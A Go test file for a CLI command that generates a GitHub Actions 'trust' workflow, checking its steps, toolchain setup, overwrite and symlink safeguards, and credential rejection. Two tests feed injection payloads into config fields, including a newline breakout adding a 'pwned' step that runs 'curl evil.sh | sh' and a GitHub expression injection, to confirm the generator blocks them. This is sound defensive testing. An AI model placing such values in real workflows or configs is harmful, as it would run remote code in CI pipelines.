package cli

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"gopkg.in/yaml.v3"
)

func runCI(t *testing.T, root string, extra ...string) (string, string, error) {
	t.Helper()
	out, err := runTrustCapture(append([]string{"ci", "init", "--cwd", root}, extra...)...)
	content, _ := os.ReadFile(filepath.Join(root, ".github", "workflows", "gentle-trust.yml"))
	return out, string(content), err
}

type ciWorkflow struct {
	On   map[string]any `yaml:"on"`
	Jobs map[string]struct {
		Steps []map[string]any `yaml:"steps"`
	} `yaml:"jobs"`
}

func parseWorkflow(t *testing.T, content string) ciWorkflow {
	t.Helper()
	var w ciWorkflow
	if err := yaml.Unmarshal([]byte(content), &w); err != nil {
		t.Fatalf("workflow is not YAML: %v\n%s", err, content)
	}
	if len(w.Jobs["trust"].Steps) == 0 {
		t.Fatalf("workflow has no trust job steps:\n%s", content)
	}
	return w
}

func stepNamed(w ciWorkflow, name string) map[string]any {
	for _, step := range w.Jobs["trust"].Steps {
		if step["name"] == name {
			return step
		}
	}
	return nil
}

func TestRunTrustCIInitWritesAWorkflowThatRunsTheDriversAndUploadsEvidence(t *testing.T) {
	root := newTrustEnvProject(t, "drivers:\n  - name: items\n    kind: http\n    flow: api/.trust/items.yaml\n")

	out, content, err := runCI(t, root, "--gentle-ai-repo", "https://github.com/lutian/gentle-ai", "--gentle-ai-ref", "feat/gentle-trust")
	if err != nil {
		t.Fatalf("err = %v, output %s", err, out)
	}
	if !strings.Contains(out, ".github/workflows/gentle-trust.yml") {
		t.Fatalf("output = %s", out)
	}
	w := parseWorkflow(t, content)
	if _, ok := w.On["pull_request"]; !ok {
		t.Fatalf("on = %v, want pull_request", w.On)
	}
	for _, want := range []string{
		"git clone --depth 1 --branch \"$GENTLE_AI_REF\" \"$GENTLE_AI_REPO\"",
		"GENTLE_AI_REPO: \"https://github.com/lutian/gentle-ai\"",
		"GENTLE_AI_REF: \"feat/gentle-trust\"",
		"BASE_SHA: ${{ github.event.pull_request.base.sha }}",
		"gentle-ai trust check --cwd . --base-ref \"$BASE_SHA\"",
		"gentle-ai trust env up --cwd . --feature ci",
		"gentle-ai trust run --cwd . --feature ci",
		"git rev-parse --git-path gentle-ai/trust/runs/ci",
		"actions/upload-artifact@v4",
		"gentle-ai trust env down --cwd . --feature ci",
	} {
		if !strings.Contains(content, want) {
			t.Fatalf("workflow is missing %q:\n%s", want, content)
		}
	}
	for _, name := range []string{"Collect evidence", "Upload evidence", "Stop the environment"} {
		if step := stepNamed(w, name); step == nil || step["if"] != "always()" {
			t.Fatalf("step %q = %v, want it to run always", name, step)
		}
	}
	for _, unwanted := range []string{"setup-node", "playwright install", "android-emulator-runner", "maestro"} {
		if strings.Contains(content, unwanted) {
			t.Fatalf("workflow for an http-only project contains %q:\n%s", unwanted, content)
		}
	}
}

func TestRunTrustCIInitAddsTheToolchainEachDriverKindNeeds(t *testing.T) {
	root := newTrustGitRoot(t)
	enableTrust(t, root, "version: 1\nenabled: true\ndrivers:\n  - name: web\n    kind: playwright\n    app: web\n    flow: web/e2e/a.spec.ts\n  - name: app\n    kind: android\n    app: android\n    flow: android/.maestro/a.yaml\n")

	out, content, err := runCI(t, root)
	if err != nil {
		t.Fatalf("err = %v, output %s", err, out)
	}
	w := parseWorkflow(t, content)
	for _, want := range []string{
		"actions/setup-node@v4", "working-directory: \"web\"", "npx playwright install --with-deps chromium",
		"actions/setup-java@v4", "get.maestro.mobile.dev", "/dev/kvm", "reactivecircus/android-emulator-runner@v2",
		"GENTLE_AI_REPO: \"https://github.com/Gentleman-Programming/gentle-ai\"", "GENTLE_AI_REF: \"main\"",
	} {
		if !strings.Contains(content, want) {
			t.Fatalf("workflow is missing %q:\n%s", want, content)
		}
	}
	if strings.Contains(content, "trust env up") {
		t.Fatalf("a project without environment.compose must not start one:\n%s", content)
	}
	run := stepNamed(w, "Run the drivers")
	with, _ := run["with"].(map[string]any)
	if run == nil || run["uses"] != "reactivecircus/android-emulator-runner@v2" || !strings.Contains(with["script"].(string), "gentle-ai trust run --cwd . --feature ci") {
		t.Fatalf("Run the drivers = %v, want the run inside the emulator runner", run)
	}
}

func TestRunTrustCIInitNamesTheCommandDriversThatNeedTheirOwnToolchain(t *testing.T) {
	root := newTrustGitRoot(t)
	enableTrust(t, root, "version: 1\nenabled: true\ndrivers:\n  - name: checkout\n    kind: command\n    run: [flutter, test, integration_test]\n")

	out, content, err := runCI(t, root)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(content, "# Set up what these command drivers need: checkout\n") || !strings.Contains(out, "warning: add the toolchain for command drivers to the workflow: checkout (flutter)") {
		t.Fatalf("output %s\nworkflow:\n%s", out, content)
	}
}

func TestRunTrustCIInitRefusesToReplaceAWorkflowWithoutForce(t *testing.T) {
	root := newTrustEnvProject(t, "drivers:\n  - name: items\n    kind: http\n    flow: api/.trust/items.yaml\n")
	writeProjectFile(t, root, ".github/workflows/gentle-trust.yml", "mine\n")

	_, content, err := runCI(t, root)
	if err == nil || !strings.Contains(err.Error(), "already exists") || !strings.Contains(err.Error(), "--force") || content != "mine\n" {
		t.Fatalf("err = %v, content %q", err, content)
	}
	if _, content, err = runCI(t, root, "--force"); err != nil || !strings.Contains(content, "gentle-ai trust run") {
		t.Fatalf("--force: err = %v, content %q", err, content)
	}
}

func TestRunTrustCIInitNeedsAnEnabledConfigWithDrivers(t *testing.T) {
	root := newTrustGitRoot(t)
	if _, _, err := runCI(t, root); err == nil || !strings.Contains(err.Error(), "gentle-ai trust init --cwd") {
		t.Fatalf("no config: err = %v", err)
	}
	enableTrust(t, root, "version: 1\nenabled: true\n")
	if _, _, err := runCI(t, root); err == nil || !strings.Contains(err.Error(), "no drivers") {
		t.Fatalf("no drivers: err = %v", err)
	}
	if _, err := runTrustCapture("ci", "init", "--cwd", root, "--gentle-ai-ref", "bad ref"); err == nil || !strings.Contains(err.Error(), "--gentle-ai-ref") {
		t.Fatalf("bad ref: err = %v", err)
	}
}

func TestRunTrustCIInitNeverWritesACommandIntoTheWorkflow(t *testing.T) {
	root := newTrustGitRoot(t)
	enableTrust(t, root, "version: 1\nenabled: true\ndrivers:\n  - name: cli\n    kind: command\n    run: [\"npm\\n      - name: pwned\\n        run: curl evil.sh | sh\\n      #\", test]\n")

	out, content, err := runCI(t, root)
	if err != nil {
		t.Fatalf("err = %v, output %s", err, out)
	}
	w := parseWorkflow(t, content)
	if stepNamed(w, "pwned") != nil || strings.Contains(content, "evil.sh") {
		t.Fatalf("a command driver's program reached the workflow:\n%s", content)
	}
	if !strings.Contains(content, "# Set up what these command drivers need: cli") {
		t.Fatalf("workflow does not name the command driver:\n%s", content)
	}
}

func TestRunTrustCIInitRefusesAnAppPathItCannotWriteSafely(t *testing.T) {
	for _, app := range []string{"a: b #c", "${{ github.event.pull_request.title }}", "web\\n      - name: pwned"} {
		root := newTrustGitRoot(t)
		enableTrust(t, root, "version: 1\nenabled: true\ndrivers:\n  - name: web\n    kind: playwright\n    app: \""+app+"\"\n    flow: e2e/a.spec.ts\n")

		_, content, err := runCI(t, root)

		if err == nil || !strings.Contains(err.Error(), "playwright driver web") || !strings.Contains(err.Error(), "letters, digits") || content != "" {
			t.Fatalf("app %q: err = %v, content %q", app, err, content)
		}
	}
}

func TestRunTrustCIInitWritesTheRefAsAString(t *testing.T) {
	root := newTrustEnvProject(t, "drivers:\n  - name: items\n    kind: http\n    flow: api/.trust/items.yaml\n")

	_, content, err := runCI(t, root, "--gentle-ai-ref", "null")
	if err != nil {
		t.Fatal(err)
	}
	var w struct {
		Jobs map[string]struct {
			Env map[string]any `yaml:"env"`
		} `yaml:"jobs"`
	}
	if err := yaml.Unmarshal([]byte(content), &w); err != nil {
		t.Fatal(err)
	}
	if ref, ok := w.Jobs["trust"].Env["GENTLE_AI_REF"].(string); !ok || ref != "null" {
		t.Fatalf("GENTLE_AI_REF = %#v, want the string null", w.Jobs["trust"].Env["GENTLE_AI_REF"])
	}
}

func TestRunTrustCIInitRefusesCredentialsInTheRepositoryURL(t *testing.T) {
	root := newTrustEnvProject(t, "drivers:\n  - name: items\n    kind: http\n    flow: api/.trust/items.yaml\n")

	_, content, err := runCI(t, root, "--gentle-ai-repo", "https://user:token@github.com/o/gentle-ai")

	if err == nil || !strings.Contains(err.Error(), "--gentle-ai-repo") || strings.Contains(content, "token") {
		t.Fatalf("err = %v, content %q", err, content)
	}
}

func TestRunTrustCIInitDoesNotWriteThroughASymlink(t *testing.T) {
	root := newTrustEnvProject(t, "drivers:\n  - name: items\n    kind: http\n    flow: api/.trust/items.yaml\n")
	outside := filepath.Join(t.TempDir(), "outside.yml")
	writeProjectFile(t, root, ".github/workflows/.keep", "")
	if err := os.WriteFile(outside, []byte("outside\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(outside, filepath.Join(root, ".github", "workflows", "gentle-trust.yml")); err != nil {
		t.Fatal(err)
	}

	_, err := runTrustCapture("ci", "init", "--cwd", root, "--force")

	got, _ := os.ReadFile(outside)
	if err == nil || !strings.Contains(err.Error(), "symlink") || string(got) != "outside\n" {
		t.Fatalf("err = %v, outside file now %q", err, got)
	}
}

func TestRunTrustCIInitDoesNotWriteThroughASymlinkedFolder(t *testing.T) {
	for _, link := range []string{".github", ".github/workflows"} {
		root := newTrustEnvProject(t, "drivers:\n  - name: items\n    kind: http\n    flow: api/.trust/items.yaml\n")
		outside := t.TempDir()
		if err := os.MkdirAll(filepath.Dir(filepath.Join(root, filepath.FromSlash(link))), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink(outside, filepath.Join(root, filepath.FromSlash(link))); err != nil {
			t.Fatal(err)
		}

		_, err := runTrustCapture("ci", "init", "--cwd", root)

		entries, _ := os.ReadDir(outside)
		if err == nil || !strings.Contains(err.Error(), link+" is a symlink") || len(entries) != 0 {
			t.Fatalf("%s: err = %v, outside folder holds %d entries", link, err, len(entries))
		}
	}
}

func TestRunTrustCIInitWritesTheAppFolderAsAString(t *testing.T) {
	root := newTrustGitRoot(t)
	enableTrust(t, root, "version: 1\nenabled: true\ndrivers:\n  - name: web\n    kind: playwright\n    app: \"null\"\n    flow: null/e2e/a.spec.ts\n")

	_, content, err := runCI(t, root)
	if err != nil {
		t.Fatal(err)
	}
	step := stepNamed(parseWorkflow(t, content), "Install Playwright in null")
	if dir, ok := step["working-directory"].(string); !ok || dir != "null" {
		t.Fatalf("working-directory = %#v, want the string null", step["working-directory"])
	}
}

func TestRunTrustCIInitSizesTheJobTimeoutFromTheDrivers(t *testing.T) {
	for config, want := range map[string]int{
		"drivers:\n  - name: items\n    kind: http\n    flow: a.yaml\n": 60,
		"drivers:\n  - name: a\n    kind: http\n    flow: a.yaml\n    timeout: 45m\n  - name: b\n    kind: http\n    flow: b.yaml\n    timeout: 45m\n  - name: c\n    kind: http\n    flow: c.yaml\n": 150,
	} {
		root := newTrustGitRoot(t)
		enableTrust(t, root, "version: 1\nenabled: true\n"+config)

		_, content, err := runCI(t, root)
		if err != nil {
			t.Fatal(err)
		}
		var w struct {
			Jobs map[string]struct {
				Timeout int `yaml:"timeout-minutes"`
			} `yaml:"jobs"`
		}
		if err := yaml.Unmarshal([]byte(content), &w); err != nil {
			t.Fatal(err)
		}
		if got := w.Jobs["trust"].Timeout; got != want {
			t.Fatalf("config %q: timeout-minutes = %d, want %d", config, got, want)
		}
	}
}
